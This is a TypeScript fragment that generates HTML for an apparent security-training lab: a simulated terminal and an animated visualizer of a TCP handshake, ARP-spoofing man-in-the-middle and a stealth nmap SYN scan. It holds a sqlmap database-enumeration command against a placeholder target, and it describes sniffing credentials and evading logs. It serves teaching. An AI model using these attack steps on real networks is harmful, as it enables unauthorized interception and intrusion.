        } else if (lower.startsWith('sqlmap')) {
          out = COMMANDS['sqlmap -u "target.corp/login.php?id=1" --dbs'];
        } else {
          out = \`bash: \${raw}: command recognized in Clavion Security Lab. Type "help" to view full command list.\`;
        }
      }

      const outDiv = document.createElement('div');
      outDiv.className = 'output';
      outDiv.textContent = out;
      item.appendChild(outDiv);
      historyEl.appendChild(item);
      terminal.scrollTop = terminal.scrollHeight;
    }

    function escapeHtml(s) {
      return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    }

    cli.addEventListener('keydown', (e) => {
      if (e.key === 'Enter') handleExec();
    });
  </script>
</body>
</html>`;
}

/**
 * Generates an interactive visual packet & network attack simulator in pure HTML/SVG/JS.
 * Demonstrates Normal Flow vs TCP 3-Way Handshake vs ARP Spoofing / MITM attack visually with animated SVG packets!
 */
export function buildPacketVisualizerHtml(title = 'Visual Network Packet & Attack Flow Simulator'): string {
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>${title}</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      background: #0b0f19;
      color: #e2e8f0;
      font-family: system-ui, -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
      padding: 20px;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
    }
    .panel {
      background: #131c2e;
      border: 1px solid #1e293b;
      border-radius: 12px;
      padding: 16px 20px;
      margin-bottom: 16px;
    }
    h1 { font-size: 18px; color: #38bdf8; margin-bottom: 6px; display: flex; align-items: center; gap: 8px; }
    p { font-size: 13px; color: #94a3b8; line-height: 1.5; }
    .controls {
      display: flex;
      flex-wrap: wrap;
      gap: 10px;
      margin-top: 12px;
    }
    .btn {
      background: #1e293b;
      color: #f1f5f9;
      border: 1px solid #334155;
      padding: 8px 16px;
      border-radius: 8px;
      font-size: 13px;
      cursor: pointer;
      font-weight: 500;
      transition: all 0.2s;
    }
    .btn:hover { background: #334155; border-color: #38bdf8; }
    .btn.active { background: #0284c7; border-color: #38bdf8; color: #fff; }
    .stage-card {
      background: #0f172a;
      border: 1px solid #1e293b;
      border-radius: 12px;
      padding: 16px;
      flex: 1;
      display: flex;
      flex-direction: column;
      position: relative;
      overflow: hidden;
    }
    svg { width: 100%; height: 320px; }
    .node-box { fill: #1e293b; stroke: #38bdf8; stroke-width: 2; rx: 8; }
    .node-attacker { fill: #2c1517; stroke: #ef4444; stroke-width: 2; rx: 8; }
    .node-server { fill: #14281f; stroke: #22c55e; stroke-width: 2; rx: 8; }
    .node-text { fill: #f8fafc; font-size: 13px; font-weight: 600; text-anchor: middle; }
    .node-sub { fill: #94a3b8; font-size: 11px; text-anchor: middle; }
    .wire { stroke: #334155; stroke-dasharray: 4 4; stroke-width: 2; }
    .wire-active { stroke: #38bdf8; stroke-width: 2.5; stroke-dasharray: none; }
    .wire-poison { stroke: #ef4444; stroke-width: 2.5; stroke-dasharray: none; }
    .packet {
      fill: #38bdf8;
      filter: drop-shadow(0 0 6px #38bdf8);
      transition: all 0.8s cubic-bezier(0.4, 0, 0.2, 1);
    }
    .packet-poison {
      fill: #ef4444;
      filter: drop-shadow(0 0 6px #ef4444);
      transition: all 0.8s cubic-bezier(0.4, 0, 0.2, 1);
    }
    .info-box {
      margin-top: 14px;
      background: #1e293b;
      border-left: 4px solid #38bdf8;
      border-radius: 0 8px 8px 0;
      padding: 12px 16px;
      font-size: 13px;
      line-height: 1.5;
    }
  </style>
</head>
<body>
  <div class="panel">
    <h1>Visual Network Flow & Attack Interception Simulator</h1>
    <p>Select an attack or network state to watch the animated packet sequence and understand how MITM, Handshakes, and Port Scans execute at the packet layer.</p>
    <div class="controls">
      <button class="btn active" id="btn-tcp" onclick="setScenario('tcp')">1. TCP 3-Way Handshake</button>
      <button class="btn" id="btn-arp" onclick="setScenario('arp')">2. ARP Spoofing / MITM Attack</button>
      <button class="btn" id="btn-syn" onclick="setScenario('syn')">3. Stealth SYN Port Scan (-sS)</button>
      <button class="btn" style="margin-left: auto; background: #0284c7;" onclick="playStep()">Step Next (Play)</button>
    </div>
  </div>

  <div class="stage-card">
    <svg viewBox="0 0 800 320" id="net-svg">
      <!-- Wires -->
      <line x1="160" y1="160" x2="400" y2="160" class="wire" id="wire-client-switch" />
      <line x1="400" y1="160" x2="640" y2="160" class="wire" id="wire-switch-server" />
      <line x1="400" y1="160" x2="400" y2="250" class="wire" id="wire-switch-attacker" />

      <!-- Nodes -->
      <!-- Client Node -->
      <g transform="translate(60, 120)">
        <rect width="140" height="80" class="node-box" />
        <text x="70" y="38" class="node-text">Client (Victim)</text>
        <text x="70" y="58" class="node-sub">192.168.1.5</text>
      </g>

      <!-- Switch/Router Node -->
      <g transform="translate(340, 120)">
        <rect width="120" height="80" class="node-box" style="stroke: #a855f7;" />
        <text x="60" y="38" class="node-text">Switch / Gateway</text>
        <text x="60" y="58" class="node-sub">192.168.1.1</text>
      </g>

      <!-- Server Node -->
      <g transform="translate(600, 120)">
        <rect width="140" height="80" class="node-server" />
        <text x="70" y="38" class="node-text">Target Server</text>
        <text x="70" y="58" class="node-sub" style="fill: #86efac;">192.168.1.10:80</text>
      </g>

      <!-- Attacker Node -->
      <g transform="translate(330, 230)" id="attacker-group">
        <rect width="140" height="70" class="node-attacker" />
        <text x="70" y="32" class="node-text" style="fill: #fca5a5;">Attacker (Kali)</text>
        <text x="70" y="52" class="node-sub" style="fill: #f87171;">192.168.1.99</text>
      </g>

      <!-- Animated Packet Circle -->
      <circle id="pkt" cx="130" cy="160" r="10" class="packet" opacity="0"></circle>
      <text id="pkt-label" x="130" y="145" fill="#38bdf8" font-size="11px" font-weight="bold" text-anchor="middle" opacity="0">SYN</text>
    </svg>

    <div class="info-box" id="info-box">
      <strong>Scenario: TCP 3-Way Handshake</strong><br>
      Step 1: Client initiates connection by sending a <code>SYN</code> packet (Seq=100) to the Server. Click <em>"Step Next"</em> to advance!
    </div>
  </div>

  <script>
    let currentScenario = 'tcp';
    let step = 0;
    const pkt = document.getElementById('pkt');
    const pktLabel = document.getElementById('pkt-label');
    const infoBox = document.getElementById('info-box');

    function setScenario(scen) {
      currentScenario = scen;
      step = 0;
      document.querySelectorAll('.controls .btn').forEach(b => b.classList.remove('active'));
      const activeBtn = document.getElementById('btn-' + scen);
      if (activeBtn) activeBtn.classList.add('active');
      renderState();
    }

    function renderState() {
      pkt.setAttribute('opacity', '0');
      pktLabel.setAttribute('opacity', '0');

      if (currentScenario === 'tcp') {
        if (step === 0) {
          infoBox.innerHTML = '<strong>TCP Handshake - Ready</strong><br>Click <em>Step Next</em> to trigger Client SYN packet.';
        } else if (step === 1) {
          movePacket(130, 160, 400, 160, 'SYN (Seq=X)', '#38bdf8', false);
          infoBox.innerHTML = '<strong>Step 1: Client -> Switch -> Server [SYN]</strong><br>Client requests a TCP connection with a randomized Initial Sequence Number (ISN).';
        } else if (step === 2) {
          movePacket(400, 160, 670, 160, 'SYN (Seq=X)', '#38bdf8', false);
          infoBox.innerHTML = '<strong>Step 1b: Packet reaches Server</strong><br>Server processes the connection request on destination port 80.';
        } else if (step === 3) {
          movePacket(670, 160, 130, 160, 'SYN-ACK (Ack=X+1, Seq=Y)', '#22c55e', false);
          infoBox.innerHTML = '<strong>Step 2: Server -> Client [SYN-ACK]</strong><br>Server acknowledges Client seq (Ack=X+1) and sends its own seq (Seq=Y). Port is verified OPEN.';
        } else if (step === 4) {
          movePacket(130, 160, 670, 160, 'ACK (Ack=Y+1)', '#38bdf8', false);
          infoBox.innerHTML = '<strong>Step 3: Client -> Server [ACK] (Handshake Complete!)</strong><br>Connection is now ESTABLISHED. Data transfer (HTTP/TLS) can now begin.';
        }
      } else if (currentScenario === 'arp') {
        if (step === 0) {
          infoBox.innerHTML = '<strong>ARP Poisoning / Man-In-The-Middle</strong><br>Attacker sends forged gratuitous ARP replies claiming: <em>"192.168.1.1 is at Attacker MAC"</em>.';
        } else if (step === 1) {
          movePacket(400, 265, 130, 160, 'Gratuitous ARP (Poison)', '#ef4444', true);
          infoBox.innerHTML = '<strong>Attack Stage 1: Poisoning Victim ARP Cache</strong><br>Attacker informs Victim that Gateway IP belongs to Attacker\\'s MAC address.';
        } else if (step === 2) {
          movePacket(130, 160, 400, 265, 'Victim Data -> Attacker', '#ef4444', true);
          infoBox.innerHTML = '<strong>Attack Stage 2: Traffic Interception (MITM)</strong><br>All Victim outbound packets now route straight into Attacker\\'s machine for sniffing / SSL stripping!';
        } else if (step === 3) {
          movePacket(400, 265, 670, 160, 'Attacker forwards to Server', '#eab308', false);
          infoBox.innerHTML = '<strong>Attack Stage 3: Forwarding & Sniffing</strong><br>Attacker logs credentials and forwards packets to real server so victim doesn\\'t notice disconnection. <em>Defense: Dynamic ARP Inspection (DAI) & HTTPS!</em>';
        }
      } else if (currentScenario === 'syn') {
        if (step === 0) {
          infoBox.innerHTML = '<strong>Stealth SYN Scan (-sS)</strong><br>Attacker sends SYN; if port is open, Server replies SYN-ACK. Attacker terminates immediately with RST so full connection is never logged.';
        } else if (step === 1) {
          movePacket(400, 265, 670, 160, 'Nmap SYN Scan', '#38bdf8', false);
          infoBox.innerHTML = '<strong>Nmap Probe: Attacker -> Server Port 80 [SYN]</strong><br>Probing target port status without completing connection.';
        } else if (step === 2) {
          movePacket(670, 160, 400, 265, 'Server [SYN-ACK] (Port Open)', '#22c55e', false);
          infoBox.innerHTML = '<strong>Target Response: SYN-ACK Received</strong><br>Nmap determines port 80 is <strong>OPEN</strong>.';
        } else if (step === 3) {
          movePacket(400, 265, 670, 160, 'Nmap [RST] (Tear down)', '#ef4444', false);
          infoBox.innerHTML = '<strong>Stealth Termination: Attacker sends RST</strong><br>Connection is immediately reset before application layer handshake finishes, leaving minimal trace in legacy application logs.';
        }
      }
    }

    function movePacket(x1, y1, x2, y2, label, color, isPoison) {
      pkt.setAttribute('cx', x1);
      pkt.setAttribute('cy', y1);
      pkt.setAttribute('fill', color);
      pkt.setAttribute('class', isPoison ? 'packet-poison' : 'packet');
      pkt.setAttribute('opacity', '1');

      pktLabel.setAttribute('x', (x1 + x2) / 2);
      pktLabel.setAttribute('y', (y1 + y2) / 2 - 12);
      pktLabel.setAttribute('fill', color);
      pktLabel.textContent = label;
      pktLabel.setAttribute('opacity', '1');

      requestAnimationFrame(() => {
        pkt.setAttribute('cx', x2);
        pkt.setAttribute('cy', y2);
      });
    }

    function playStep() {
      step = (step + 1) % 5;
      if (step === 0) step = 1;
      renderState();
    }
  </script>
</body>
</html>`;
}
